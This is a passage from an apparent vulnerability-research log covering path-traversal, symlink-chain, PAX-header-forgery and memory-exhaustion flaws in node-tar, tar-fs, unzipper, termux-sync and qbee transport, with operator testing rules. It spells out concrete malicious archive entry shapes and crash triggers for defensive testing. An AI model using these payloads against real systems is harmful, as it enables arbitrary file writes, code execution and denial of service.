- **In-archive symlink chain** ([GHSA-gvrf-jx37-rjv5](https://github.com/advisories/GHSA-gvrf-jx37-rjv5), [GHSA-6wwr-g865-f46r](https://github.com/advisories/GHSA-6wwr-g865-f46r), [GHSA-4pf9-5fpx-xmr6](https://github.com/advisories/GHSA-4pf9-5fpx-xmr6), [GHSA-3wwj-8j6r-q339](https://github.com/advisories/GHSA-3wwj-8j6r-q339)): `l1 -> .` then `esc -> l1/../outside.txt` (lexically `outside.txt`, actually `<cwd>/../outside.txt`); `a/b -> ../x` then `a/c -> b/../..` (lexically the root, actually `<cwd>/../..`); `x/y -> ..` then `l -> x/y/../secret.txt` (checked as `cwd/x/secret.txt`, really `cwd/../secret.txt`); `sub/up -> ..` then `esc -> sub/up/..` (checked as `sub`, really `<cwd>/..`). All four are the same primitive: the check collapses `..` before considering symlinks, the kernel resolves the symlink first.
- **Async deadlock** ([GHSA-98v3-7xjr-fg83](https://github.com/advisories/GHSA-98v3-7xjr-fg83)): when a `Link` or `SymbolicLink` entry's `linkpath` is an ancestor (or descendant) of the entry's own `path`, the `PathReservations` queue enters an unsatisfiable state; `tar.x()` never resolves or rejects, no warning, every entry after the poison entry is silently skipped. ~1.5 KB archive.
- **Non-finite PAX size** ([GHSA-ph3c-p786-j4rp](https://github.com/advisories/GHSA-ph3c-p786-j4rp)): a PAX extended header (typeflag `x`) with `size=Infinity` is coerced to `Infinity` and accepted (`Infinity >= 0` is true); the non-finite size propagates into the entry-body state machine and the numeric header encoder, causing extraction entry loss and an uncaught exception when re-packing.
- **Zstd magic crash** ([GHSA-72fp-85cc-g945](https://github.com/advisories/GHSA-72fp-85cc-g945)): a 4-byte file with the zstd magic (`28 b5 2f fd`) triggers `new ZstdDecompress({})` with no error handling; on a runtime without native zstd (Node 18.x, 20.x, 21.x, 22.0-22.14, 23.0-23.7), minizlib's constructor throws `TypeError` synchronously inside the file-read stream's data callback, the async `tar.t()`/`tar.x()` promise never settles, and the exception is uncaught, killing the process.

Operator rules:

1. **Lexical-vs-kernel differential is the fingerprint.** Every node-tar containment check runs `path.posix.normalize(path.posix.join(entryDir, linkpath))` and compares against the root; the kernel resolves symlinks before applying `..`. The test battery: `s1 -> .` + `s2 -> s1/../secret.txt`, `x/.` entry, backslash-padded segments, in-archive chain (`l1 -> .` then `esc -> l1/../outside.txt`), and `sub/up -> ..` + `esc -> sub/up/..`. Any of these should be rejected by a correct extractor; if the target accepts them, the check is lexical.
2. **`/.`-suffixed entry paths shift the check base.** Entries ending in `/.` are a one-character-class bypass of any `dirname(entry.path)`-based containment check. Test `x/.` as a first-class shape, not just `..`.
3. **Non-finite PAX sizes.** Any extractor that parses PAX extended headers should reject non-finite `size` values (`Infinity`, `NaN`) before applying them; `Infinity >= 0` is true, so a `>= 0` guard is insufficient.
4. **Zstd magic on runtimes without native zstd.** A 4-byte file with the zstd magic is a process-crash trigger on Node 18/20/21/22.0-22.14/23.0-23.7; the fix is to guard the decompressor construction, not to reject the magic.
5. **Async deadlock on hierarchical linkpath.** A `Link`/`SymbolicLink` entry whose `linkpath` is an ancestor or descendant of its own `path` hangs `tar.x()` permanently; the promise never settles and no warning is raised. Test with a 1.5 KB archive.

Sibling genealogy: this page's Nov 26 torchvision/lastversion/JAL cluster (blessed helpers without containment), the qbee prefix check (Nov 16), the GNOME Epiphany libarchive defaults (Nov 27), and the busybox tar deferred-link escape (Oct 9). The sentence stays: containment is a property of the extractor call, not the archive format.

## December 2 follow-up (second wave): node-tar PAX framing and metadata-body smuggling (GHSA-wpwg-r92p-fjjh, GHSA-rgjp-p5j7-w36x, GHSA-qv2w-fc3h-pm27, GHSA-p96f-8xj2-g85p, GHSA-mpg7-vg3p-wc3m, GHSA-ffhw-4r4q-5cwv, GHSA-7c32-79xj-j3jp; all high/medium, tar < 8.0.0 / < 8.0.2, fixed 8.0.0/8.0.2)

Seven more GHSAs published 2026-12-02T01:10-01:45Z, all on the same package, all fixed in tar 8.0.0 (path-reservation one in 8.0.2). The shared root cause is the same page's thesis applied to the PAX extended-header parser: the format frames records by declared byte length, node-tar splits on newlines and re-validates each fragment, so attacker-controlled bytes inside a value become independent records.

- **Newline-in-PAX record forgery** ([GHSA-mpg7-vg3p-wc3m](https://github.com/advisories/GHSA-mpg7-vg3p-wc3m), [GHSA-rgjp-p5j7-w36x](https://github.com/advisories/GHSA-rgjp-p5j7-w36x)): `parseKV` splits the PAX body on every `\n` and validates each line by `declaredLen === byteLength(line) + 1`. A record whose value contains a newline is dropped (the true record fails the check), and any post-newline fragment that itself forms a self-valid `<length> key=value` line is applied as a real extended-header field. Verified end-to-end: a filename `é\n21 path=package.json\n` packs with GNU tar, node-tar extracts it as `package.json` and the injected `postinstall` runs on Windows. The creation side (`encodeField`) writes values verbatim with no escaping, so node-tar-produced archives carry the same forged records. Distinct from the NUL-byte crash (GHSA-gvwx-54wh-qm9j): this is silent record forgery / attribute override, not a crash.
- **NUL-byte truncation without the `s` flag** ([GHSA-wpwg-r92p-fjjh](https://github.com/advisories/GHSA-wpwg-r92p-fjjh)): names are cut at the first NUL with `.replace(/\0.*/, '')`; without the `s` flag, `.` does not match `\n`, `\r`, U+2028 or U+2029, so a line terminator after the NUL leaves the NUL in the name. In async extraction the surviving NUL reaches `fs` and throws; with `strip`, the surviving characters make node-tar's view of the name differ from other tools'. Same regex used for ustar names, GNU long-name/long-link data, and PAX values (the GHSA-gvwx fix site).
- **PAX size applied to meta entries** ([GHSA-qv2w-fc3h-pm27](https://github.com/advisories/GHSA-qv2w-fc3h-pm27)): `ReadEntry` copies the PAX `size` onto GNU long-name/long-link and PAX header meta entries, and the parser uses that value to frame the meta body. VULN-001: meta entries framed by the PAX-overridden size (the GHSA-vmf3 fix stopped `Header.decode` from applying extended-header values to non-file blocks, but `ReadEntry` still does it). VULN-004: `maxMetaEntrySize` is checked against the PAX-overridden `entry.size` while the meta buffer accumulates `header.size` bytes, so the limit can be exceeded. VULN-005: `ReadEntry` applies the global header after the local one (global values override local, the reverse of PAX semantics) and applies a global `linkpath`, which `Header` excludes. VULN-003: re-packing (`c`/`r`/`u` with `@archive`) writes the header size from `entry.size` while the body length comes from the block count, so a mismatch puts extra entries into the output archive.
- **Metadata-body file smuggling** ([GHSA-p96f-8xj2-g85p](https://github.com/advisories/GHSA-p96f-8xj2-g85p)): consecutive PAX headers make node-tar interpret a block inside a PAX metadata body as a real filesystem entry. `Header.decode()` correctly refuses to apply pending PAX fields to the second PAX header (raw type flag check), so its decoded size is the physical value; `ReadEntry` then copies the pending PAX object onto the entry without an entry-type guard, leaving `entry.meta = true`, `entry.remain = 512`, `entry.blockRemain = 512`, `entry.size = 0`. The parser selects the metadata state using the overwritten public `entry.size`; when it is zero, neither the `ignore` nor `meta` branch changes parser state, and the next 512-byte block is processed as a tar header instead of being consumed as the second PAX entry's metadata body. `tar.list()` and `tar.extract()` both expose the hidden entry; extraction can truncate an existing file inside the destination directory. Residual path around the GHSA-vmf3 fix (7.5.16).
- **Global PAX header injects linkpath into tar.Parser entries** ([GHSA-ffhw-4r4q-5cwv](https://github.com/advisories/GHSA-ffhw-4r4q-5cwv)): a Global Extended Header (PAX type `g`) with a `linkpath` field injects that value into every entry returned by `tar.Parser`, including plain `File` and `Directory` entries, with zero warnings under `strict: true`. `header.js`'s `#slurp()` correctly excludes `linkpath` when `gex` is true; `read-entry.js`'s `#slurp()` only excludes `path`, so `entry.linkpath` is set to the attacker's value with no warning raised. `tar.x()`/`tar.extract()` are not vulnerable (the `STRIPABSOLUTEPATH` guard fires after `ReadEntry` is constructed and blocks the traversal at extraction time); direct `tar.Parser`/`tar.list()` consumers that trust `entry.linkpath` are.
- **Path-reservation bookkeeping** ([GHSA-7c32-79xj-j3jp](https://github.com/advisories/GHSA-7c32-79xj-j3jp)): the GHSA-f5x3-32g6-xq36 fix bounded the depth (component count) of `entry.path` with `maxDepth`, but the path-reservation code still computes every ancestor prefix of each reserved path, and its cost grows with the number of components multiplied by the path length. `linkpath` has no depth or length bound and is reserved for every entry type; `getDirs` cost is quadratic in its length, so an archive of a few hundred bytes compressed aborts the Node process. Within `maxDepth`, very long components make the same computation exhaust memory. Reservation state and some caches are never released for the life of an extraction.

Operator rules:

1. **PAX record framing is byte-length, not newline-split.** Any extractor that parses PAX extended headers should consume records by declared byte length; splitting on `\n` and re-validating each line is the bug. Test with a filename containing a newline plus a forged `<length> key=value` tail; the forged record should not be applied.
2. **NUL-byte truncation needs the `s` flag.** `.replace(/\0.*/, '')` without `s` leaves the NUL in place when a line terminator follows it; use `/\0[\s\S]*/` or equivalent.
3. **Meta-entry size is not the PAX-overridden size.** `maxMetaEntrySize` checks and meta-body accumulation should use the same source; `ReadEntry` should apply the global header before the local one (PAX semantics) and exclude `linkpath` from global headers.
4. **Consecutive PAX headers can hide entries.** A block inside a PAX metadata body can be processed as a real filesystem entry; test with a crafted archive containing two consecutive PAX headers.
5. **Global PAX header linkpath is a Parser-level injection.** `tar.Parser`/`tar.list()` consumers that trust `entry.linkpath` without revalidating are exposed; `tar.x()` is not.
6. **Path-reservation cost is quadratic in linkpath length.** A few-hundred-byte archive with a long `linkpath` can abort the process; `maxDepth` bounds component count, not length.

Sibling genealogy: this page's Nov 26 torchvision/lastversion/JAL cluster (blessed helpers without containment), the qbee prefix check (Nov 16), the GNOME Epiphany libarchive defaults (Nov 27), the busybox tar deferred-link escape (Oct 9), and the first December 2 node-tar wave (lexical linkpath checks vs kernel resolution). The sentence stays: containment is a property of the extractor call, not the archive format.

## December 2 follow-up (third wave): node-tar memory amplification, uncatchable OOM and unbounded zero-size queue (GHSA-xm6h-2993-3ch9, GHSA-9hmx-4f52-v64x; both high, tar < 8.0.0, fixed 8.0.0)

Two more GHSAs published 2026-12-02T18:28-18:33Z, both on the same package, both fixed in tar 8.0.0. The shared root cause is the same page's thesis applied to memory accounting: the ratio/depth guards bound work, not memory held at once.

- **PathReservations.getDirs() quadratic memory amplification** ([GHSA-xm6h-2993-3ch9](https://github.com/advisories/GHSA-xm6h-2993-3ch9), CVE-2026-140230): `getDirs()` materializes every parent-directory prefix of a path as individual strings, O(N^2) in the number of segments. The `maxDepth=1024` guard applies only to `entry.path`, never to `entry.linkpath`, so a shallow `entry.path` plus a deeply-nested `linkpath` (GNU K LongLink record, up to 1 MiB, ~524000 segments) bypasses the guard entirely. A 181-byte gzip archive with a 10000-segment linkpath causes an instant fatal V8 OOM (`FATAL ERROR: Reached heap limit Allocation failed`) that no try/catch, Promise .catch(), or `process.on('uncaughtException')` intercepts, because the exhaustion happens inside PathReservations processing before any filesystem syscall. Distinct from GHSA-7c32-79xj-j3jp (path-reservation bookkeeping cost): this one is the getDirs() prefix-materialization itself, and the failure mode is uncatchable process kill, not a slowdown.
- **Decompression within the ratio limit is buffered without backpressure** ([GHSA-9hmx-4f52-v64x](https://github.com/advisories/GHSA-9hmx-4f52-v64x), CVE-2026-140231): the GHSA-23hp-3jrh-7fp fix (7.5.19) aborts when total decompressed size exceeds `maxDecompressionRatio` times the compressed size, but that bounds total work, not memory held at once. When reading from a file, each read chunk is inflated synchronously and its output buffered in a paused `ReadEntry`, so memory use is not bounded while staying under the ratio. In the same write, zero-size entries are queued without any limit. A service that extracts or lists untrusted compressed archives can be made to use much more memory than the archive size suggests, without hitting the ratio limit.

Operator rules:

1. **Guards bound work, not memory.** `maxDecompressionRatio` and `maxDepth` are work/depth bounds; memory held at once is a separate axis. Test with a shallow `entry.path` and a deeply-nested `linkpath` (GNU K LongLink); the archive should not be able to kill the process.
2. **Uncatchable OOM is a distinct failure mode.** V8 heap exhaustion inside PathReservations processing aborts the process before any error handler runs; a service that extracts archives must treat the process as the unit of isolation, not the try/catch.
3. **Zero-size entries queue without bound.** A crafted archive with many zero-size entries can accumulate unbounded queue state; test with a large number of zero-size entries and confirm the queue is bounded or the process survives.

Sibling genealogy: this page's Nov 26 torchvision/lastversion/JAL cluster, the qbee prefix check (Nov 16), the GNOME Epiphany libarchive defaults (Nov 27), the busybox tar deferred-link escape (Oct 9), and the first two December 2 node-tar waves (lexical linkpath checks vs kernel resolution; PAX framing and metadata-body smuggling). The sentence stays: containment is a property of the extractor call, not the archive format.

## December 3 follow-up: termux-sync restore extracts into the parent of the backup root, not the root itself (GHSA-x9x8-xcv7-5x5g / CVE-2026-141553, medium, 1.3.6)

`termux-sync restore` extracts each archive into the **parent** of the directory that archive is supposed to hold. The containment check then compares members against that wider directory, so an archive declared as `usr_etc` or `usr_lib` can write anywhere under `$PREFIX`, including `$PREFIX/bin`. This is a residual gap in the fix for GHSA-259w-wmqg-fp76 / CVE-2026-86046: the guards that advisory added all work, but the choice of destination they are checked against is wrong.

Operator rules:

1. **The containment check is only as strong as the destination it compares against.** A guard that validates members against `$PREFIX` (the parent) instead of `$PREFIX/etc` (the intended root) passes every member that stays under `$PREFIX`, including `bin/sh`. Test the destination, not just the guard.
2. **The `home` variant is weaker.** A `home` archive legitimately overwrites `$HOME/.bashrc`, which already gives code execution at the next login shell, so the escape adds less there. The claim to keep is the `usr_etc` and `usr_lib` one: an attacker can ship a manifest that declares only `usr_etc`, with no `home` archive and nothing touching `$HOME`, and still take `$PREFIX/bin`. The victim consented to restoring configuration.
3. **`usr_lib` is in `BACKUP_ITEMS` but never produced.** `cmd_backup` only ever produces `home` and `usr_etc` archives (`:1394-1397`). A manifest containing a `usr_lib` key is therefore always forged, and it is accepted anyway. Enumerate the manifest keys the target accepts, then check each against the archives the backup actually produces.
4. **Fingerprint the backup format.** The fix (1.3.7) requires every archive member to start with the folder name the backup would have produced (`etc`, `lib`, `home`). State the version and the manifest shape in the report.

Sibling genealogy: this page's Nov 26 torchvision/lastversion/JAL cluster, the qbee prefix check (Nov 16), the GNOME Epiphany libarchive defaults (Nov 27), the busybox tar deferred-link escape (Oct 9), and the December 2 node-tar waves. The sentence stays: containment is a property of the extractor call, not the archive format.

## December 5 06:1xZ follow-up: tar-fs symlink-chain traversal escapes the extraction directory ([GHSA-pch6-x565-qvw7](https://github.com/advisories/GHSA-pch6-x565-qvw7) / CVE-2026-145489, high, tar-fs before 2.1.6 and 3.x before 3.1.4)

tar-fs extracts archives where later entries traverse through earlier symlinks, creating links outside the destination to write or read files. The chain is: an early entry creates a symlink pointing outside the destination, a later entry's path resolves through that symlink, and the write lands outside the intended root. The same two-stage shape as this page's first finding (stage one creates a symlink, stage two writes through it), but the chain is *within a single archive* rather than across two archives.

- **Single-archive two-stage chain.** The first entry creates a symlink (e.g. `link` -> `../outside`), the second entry writes `link/file.txt`, and the write lands at `../outside/file.txt`. The containment check compares the lexical path (`link/file.txt`) against the destination, which passes, but the kernel resolves the symlink and writes outside.
- **Lexical-vs-kernel differential, third sighting.** This is the same class as the qbee prefix check (Nov 16), the ansible-galaxy abspath-vs-realpath leg (Oct 9), and the node-tar lexical linkpath checks (Dec 2): the guard compares the lexical path, the kernel resolves the symlink, and the two disagree. The fix shape is the same: resolve-and-contain after the symlink is created, not before.
- **Validation boundary:** disposable tar-fs instance, crafted tarball with a symlink entry followed by a descendant entry, marker file outside the destination. Never target production extraction roots.

## December 7 follow-up: unzipper sibling-prefix Zip Slip ([GHSA-2756-j7rr-9464](https://github.com/advisories/GHSA-2756-j7rr-9464) / CVE-2026-59972, high, unzipper <= 0.12.3, no patched version)

`unzipper` (npm, latest 0.12.3) validates extracted paths with `extractPath.indexOf(opts.path) != 0`, a raw string-prefix check with no trailing-separator boundary. An archive entry `../dest-evil/escaped.txt` with destination `/tmp/dest` resolves to `/tmp/dest-evil/escaped.txt`, which passes the prefix test even though it is outside the extraction root. The classic `../../` vector stays blocked, so this is a bypass of the existing mitigation, not the original CVE-2018-1002203 issue. The same flaw exists in `lib/Open/directory.js`.

- **Sibling-prefix bypass, not traversal.** The escape primitive is a sibling directory whose name shares the destination's prefix (`out` vs `out-evil`), not a `..` segment. The fix shape is the same as the qbee/node-tar/Go-context legs on this page: compare with a separator-aware boundary (`path.relative(root, target)` and reject `..` or absolute results), not `startsWith`.
- **Grep fingerprint:** `indexOf(`/`startsWith(` near `path.join`/`path.resolve` in archive extractors with no separator appended to the root side.
- **Validation boundary:** disposable unzipper instance, crafted ZIP with a `../<basename>-evil/` entry, marker file outside the destination. Never target production extraction roots.

Sibling genealogy: this page's Nov 26 torchvision/lastversion/JAL cluster, the qbee prefix check (Nov 16), the GNOME Epiphany libarchive defaults (Nov 27), the busybox tar deferred-link escape (Oct 9), the December 2 node-tar waves, the December 5 tar-fs chain, and the December 7 unzipper sibling-prefix leg. The sentence stays: containment is a property of the extractor call, not the archive format.

## December 17 follow-up: qbee transport intermediate-symlink bypass of the v1.26.25 fix ([GHSA-6jjj-57g2-ph6c](https://github.com/advisories/GHSA-6jjj-57g2-ph6c) / CVE-2026-55828, medium, CWE-22 / CWE-59, go.qbee.io/transport before 1.26.27)

This is an incomplete fix of the same CVE tracked on the June 19 page (GHSA-f9m7-vc86-p6jj). v1.26.25 blocked the final-symlink overwrite variant by removing the target path and opening with `O_EXCL`, but validation evaluated the path lexically while the kernel resolved intermediate symlinks, so a directory component that is a symlink still escaped:

- `d` is a symlink pointing to `.` (the current directory).
- `evil` is a symlink pointing to `d/..`, which lexically collapses to the extraction root.
- Then `evil/outside-dir/` (directory entry) and `evil/outside-dir/payload.txt` (file entry) extract to a path that passes validation and lands outside the destination.

Fixed in v1.26.27 (commit `efafee959ac192f4082f2667f5c2adfd2afb8105`).

Operator rules:

1. **After a final-symlink fix, move the symlink one component inward.** Enumerate every position a symlink can occupy in an extraction chain: the final target, an intermediate directory component, and a directory created before its contents are written. The final-symlink check does not cover any of the others.
2. **Validation target is lexical; kernel target is resolved.** The archive entry string is validated against the destination, then the kernel resolves `link/..` differently. Test payloads with symlink targets that lexically collapse into the root but resolve outside it (`d/..`, `./`, chained components).
3. **Entry order is the primitive.** Directory or symlink entries that create the chain must precede the file entry. Build archives with a sequence: intermediate symlink, collapsing symlink, directory entry, payload file, and a marker file outside the root.
4. **Fixed-version check:** qbee transport 1.26.25 and 1.26.26 remain vulnerable; require 1.26.27 or later.
5. **Validation boundary:** disposable qbee transport instance, temp extraction root, marker file outside the root. Never run the archive against a production extraction directory.
